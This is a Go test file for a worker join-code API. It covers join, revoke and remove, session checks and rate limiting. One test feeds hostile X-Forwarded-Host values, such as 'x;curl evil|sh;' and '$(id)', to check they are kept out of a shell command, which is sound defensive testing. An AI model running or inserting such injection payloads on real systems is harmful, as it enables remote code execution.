package api_test

import (
	"net/http"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/Harshksaw/agent-control-pane/go/internal/platform/ids"
)

type joinCodeJSON struct {
	Code      string    `json:"code"`
	ExpiresAt time.Time `json:"expires_at"`
	Command   string    `json:"command"`
}

// newCode asks for a join code as a signed-in browser would.
func (e *env) newCode(t *testing.T, token string, hdr ...string) joinCodeJSON {
	t.Helper()
	var c joinCodeJSON
	resp := send(t, http.DefaultClient, "POST", e.srv.URL+"/api/v1/join-codes", e.srv.URL, nil, &c,
		append([]string{"Cookie", "ro_session=" + token}, hdr...)...)
	if resp.StatusCode != http.StatusCreated {
		t.Fatalf("POST /join-codes = %d, want 201", resp.StatusCode)
	}
	return c
}

// join exchanges a code as ro-worker would: no session, no Origin.
func (e *env) join(t *testing.T, code, workerID string, into any) int {
	t.Helper()
	body := map[string]string{"code": code, "worker_id": workerID, "display_name": "build box", "os": "linux", "architecture": "arm64"}
	return send(t, http.DefaultClient, "POST", e.srv.URL+"/api/v1/workers/join", "", body, into).StatusCode
}

func (e *env) revoke(t *testing.T, token, workerID string) int {
	t.Helper()
	return send(t, http.DefaultClient, "POST", e.srv.URL+"/api/v1/workers/"+workerID+"/revoke", e.srv.URL, nil, nil,
		"Cookie", "ro_session="+token).StatusCode
}

func TestJoinCodeCommandUsesTheRequestHost(t *testing.T) {
	e := newEnv(t, envOptions{origins: []string{"ro.example.com", "*.example.net"}})
	tok := e.signIn(t)
	host := strings.TrimPrefix(e.srv.URL, "http://")

	c := e.newCode(t, tok)
	if len(c.Code) != 9 || time.Until(c.ExpiresAt) > 15*time.Minute || time.Until(c.ExpiresAt) < 14*time.Minute {
		t.Errorf("code = %+v", c)
	}
	if want := "ro-worker join --server https://" + host + " --code " + c.Code; c.Command != want {
		t.Errorf("command = %q, want %q", c.Command, want)
	}
	// Behind the dashboard's proxy the browser's host is in X-Forwarded-Host.
	c = e.newCode(t, tok, "X-Forwarded-Host", "ro.example.com")
	if want := "ro-worker join --server https://ro.example.com --code " + c.Code; c.Command != want {
		t.Errorf("proxied command = %q, want %q", c.Command, want)
	}
	// A forwarded host RO_WEB_ORIGINS does not allow, or that is not a plain
	// host, is ignored: the command is pasted into a shell.
	for _, fwd := range []string{"evil.example.org", "x;curl evil|sh;.example.net", "a b.example.net", "$(id).example.net"} {
		c = e.newCode(t, tok, "X-Forwarded-Host", fwd)
		if want := "ro-worker join --server https://" + host + " --code " + c.Code; c.Command != want {
			t.Errorf("X-Forwarded-Host %q: command = %q, want %q", fwd, c.Command, want)
		}
	}
}

func TestJoinAndRevoke(t *testing.T) {
	e := newEnv(t, envOptions{})
	a := e.signIn(t)
	b, _ := e.addAccount(t, "second@example.com")
	id := ids.New(ids.Worker)

	code := e.newCode(t, a).Code
	var joined struct {
		WorkerID string `json:"worker_id"`
		Secret   string `json:"secret"`
	}
	if got := e.join(t, code, id, &joined); got != http.StatusOK || joined.WorkerID != id || !strings.HasPrefix(joined.Secret, "rowk_") {
		t.Fatalf("join = %d %+v, want 200 with a rowk_ secret", got, joined)
	}
	var p map[string]any
	if got := e.join(t, code, ids.New(ids.Worker), &p); got != http.StatusNotFound || p["title"] != "Not Found" {
		t.Errorf("second use = %d %v, want a 404 problem", got, p)
	}
	if got := e.get(t, a, "/api/v1/workers/"+id, nil); got != http.StatusOK {
		t.Errorf("A cannot see the worker it joined: %d", got)
	}

	// Re-joining issues a new secret and revokes the old one, so a connection
	// still holding the old secret is closed.
	if got := e.join(t, e.newCode(t, a).Code, id, &joined); got != http.StatusOK {
		t.Fatalf("re-join = %d, want 200", got)
	}
	if got := e.conns.list(); !slices.Contains(got, id) {
		t.Errorf("disconnected after re-join: %v, want %s", got, id)
	}

	if got := e.join(t, e.newCode(t, b).Code, id, &p); got != http.StatusForbidden {
		t.Errorf("B joining A's worker = %d %v, want 403", got, p)
	}
	if got := e.join(t, code, "worker_nope", &p); got != http.StatusBadRequest {
		t.Errorf("bad worker id = %d %v, want 400", got, p)
	}

	if got := e.revoke(t, b, id); got != http.StatusNotFound {
		t.Errorf("B revoking A's worker = %d, want 404", got)
	}
	if got := e.revoke(t, a, ids.New(ids.Worker)); got != http.StatusNotFound {
		t.Errorf("revoking an unknown worker = %d, want 404", got)
	}
	if got := e.revoke(t, a, id); got != http.StatusNoContent {
		t.Errorf("A revoking its worker = %d, want 204", got)
	}
}

func (e *env) remove(t *testing.T, token, workerID string, into any) int {
	t.Helper()
	return send(t, http.DefaultClient, "DELETE", e.srv.URL+"/api/v1/workers/"+workerID, e.srv.URL, nil, into,
		"Cookie", "ro_session="+token).StatusCode
}

func TestRemoveWorker(t *testing.T) {
	e := newEnv(t, envOptions{})
	a := e.signIn(t)
	b, _ := e.addAccount(t, "second@example.com")

	// Joined but never connected: offline.
	id := ids.New(ids.Worker)
	if got := e.join(t, e.newCode(t, a).Code, id, nil); got != http.StatusOK {
		t.Fatalf("join = %d", got)
	}
	if got := e.remove(t, b, id, nil); got != http.StatusNotFound {
		t.Errorf("B removing A's worker = %d, want 404", got)
	}
	if got := e.remove(t, a, ids.New(ids.Worker), nil); got != http.StatusNotFound {
		t.Errorf("removing an unknown worker = %d, want 404", got)
	}
	if got := e.remove(t, a, id, nil); got != http.StatusNoContent {
		t.Fatalf("A removing its offline worker = %d, want 204", got)
	}
	if got := e.get(t, a, "/api/v1/workers/"+id, nil); got != http.StatusNotFound {
		t.Errorf("GET a removed worker = %d, want 404", got)
	}
	var list struct {
		Workers []struct {
			ID string `json:"id"`
		} `json:"workers"`
	}
	if got := e.get(t, a, "/api/v1/workers", &list); got != http.StatusOK || len(list.Workers) != 0 {
		t.Errorf("GET /workers = %d %+v, want no workers", got, list)
	}
	if got := e.conns.list(); !slices.Contains(got, id) {
		t.Errorf("disconnected = %v, want %s", got, id)
	}
	if got := e.remove(t, a, id, nil); got != http.StatusNotFound {
		t.Errorf("removing twice = %d, want 404", got)
	}

	// Joining again brings it back.
	if got := e.join(t, e.newCode(t, a).Code, id, nil); got != http.StatusOK {
		t.Fatalf("re-join = %d", got)
	}
	if got := e.get(t, a, "/api/v1/workers/"+id, nil); got != http.StatusOK {
		t.Errorf("GET a re-joined worker = %d, want 200", got)
	}

	online := e.openWorker(t, e.ownerID)
	var p map[string]any
	if got := e.remove(t, a, online, &p); got != http.StatusConflict || p["code"] != "worker_online" {
		t.Errorf("removing an online worker = %d %v, want 409 worker_online", got, p)
	}
}

func TestJoinRoutesNeedASessionExceptTheExchange(t *testing.T) {
	e := newEnv(t, envOptions{})
	for _, path := range []string{"/api/v1/join-codes", "/api/v1/workers/" + ids.New(ids.Worker) + "/revoke"} {
		if resp := send(t, http.DefaultClient, "POST", e.srv.URL+path, e.srv.URL, nil, nil); resp.StatusCode != http.StatusUnauthorized {
			t.Errorf("POST %s without a session = %d, want 401", path, resp.StatusCode)
		}
	}
	if resp := send(t, http.DefaultClient, "DELETE", e.srv.URL+"/api/v1/workers/"+ids.New(ids.Worker), e.srv.URL, nil, nil); resp.StatusCode != http.StatusUnauthorized {
		t.Errorf("DELETE a worker without a session = %d, want 401", resp.StatusCode)
	}
	// No session and no Origin: an unknown code is a 404, not a 401 or 403.
	if got := e.join(t, "AAAA-AAAA", ids.New(ids.Worker), nil); got != http.StatusNotFound {
		t.Errorf("join with no session = %d, want 404", got)
	}
}

func TestJoinRateLimitIs429(t *testing.T) {
	e := newEnv(t, envOptions{})
	for i := 0; i < 10; i++ {
		e.join(t, "AAAA-AAAA", ids.New(ids.Worker), nil)
	}
	resp := send(t, http.DefaultClient, "POST", e.srv.URL+"/api/v1/workers/join", "",
		map[string]string{"code": "AAAA-AAAA", "worker_id": ids.New(ids.Worker), "os": "linux", "architecture": "arm64"}, nil)
	if resp.StatusCode != http.StatusTooManyRequests || resp.Header.Get("Retry-After") == "" {
		t.Errorf("11th attempt = %d, Retry-After %q; want 429 with Retry-After", resp.StatusCode, resp.Header.Get("Retry-After"))
	}
}
